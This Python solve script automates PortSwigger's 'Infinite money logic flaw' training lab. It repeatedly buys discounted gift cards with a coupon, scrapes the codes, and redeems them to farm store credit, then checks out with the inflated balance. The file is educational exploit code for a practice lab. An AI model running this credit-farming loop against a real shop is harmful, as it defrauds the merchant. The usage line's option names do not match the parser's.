#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Infinite money logic flaw.

Loop: buy $10 gift card with SIGNUP30 (costs $7) → redeem for $10 → net +$3.
Repeat until balance exceeds $1337, then buy the jacket.

Usage:
    python solve.py <lab_url> <session_cookie> [--gift-card-product-id N] [--jacket-id N]
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

COUPON = "SIGNUP30"
TARGET_BALANCE = 1337.0


def get_csrf(s, url):
    r = s.get(url)
    m = re.search(r'name="csrf" value="([^"]+)"', r.text)
    return m.group(1) if m else None


def get_balance(s, lab):
    r = s.get(f"{lab}/my-account")
    m = re.search(r'Store credit:\s*\$([0-9.]+)', r.text)
    return float(m.group(1)) if m else None


def one_cycle(s, lab, gift_card_id):
    # Add gift card to cart
    s.post(f"{lab}/cart", data={"productId": gift_card_id, "redir": "PRODUCT", "quantity": 1})

    # Apply discount
    s.post(f"{lab}/cart/coupon", data={"coupon": COUPON})

    # Checkout
    csrf = get_csrf(s, f"{lab}/cart")
    if not csrf:
        return None
    s.post(f"{lab}/cart/checkout", data={"csrf": csrf})

    # Get gift card code from confirmation
    r = s.get(f"{lab}/cart/order-confirmation?order-confirmed=true")
    code = re.search(r'<td>([A-Za-z0-9]{4}-[A-Za-z0-9]{4}-[A-Za-z0-9]{4}-[A-Za-z0-9]{4})</td>', r.text)
    if not code:
        return None
    gift_card_code = code.group(1)

    # Redeem gift card
    csrf2 = get_csrf(s, f"{lab}/my-account")
    s.post(f"{lab}/gift-card", data={"gift-card": gift_card_code, "csrf": csrf2})
    return gift_card_code


def main():
    parser = argparse.ArgumentParser(description="Solve Infinite Money Logic Flaw lab")
    parser.add_argument("lab_url")
    parser.add_argument("session")
    parser.add_argument("--gift-card-id", type=int, default=2)
    parser.add_argument("--jacket-id", type=int, default=1)
    args = parser.parse_args()

    lab = args.lab_url.rstrip("/")
    s = requests.Session()
    s.cookies.set("session", args.session)
    s.verify = False

    balance = get_balance(s, lab)
    print(f"[*] Starting balance: ${balance}")

    cycle = 0
    while balance is None or balance < TARGET_BALANCE:
        code = one_cycle(s, lab, args.gift_card_id)
        balance = get_balance(s, lab)
        cycle += 1
        if cycle % 10 == 0:
            print(f"  [{cycle}] Balance: ${balance}  (last code: {code})")
        if cycle > 500:
            print("[-] Too many cycles — stopping.")
            break

    print(f"\n[+] Balance: ${balance} — buying jacket...")
    csrf = get_csrf(s, lab)
    s.post(f"{lab}/cart", data={"productId": args.jacket_id, "redir": "PRODUCT", "quantity": 1})
    csrf2 = get_csrf(s, f"{lab}/cart")
    r = s.post(f"{lab}/cart/checkout", data={"csrf": csrf2})
    print("[+] Done — lab solved!" if "order" in r.text.lower() else f"[-] Checkout status: {r.status_code}")


if __name__ == "__main__":
    main()
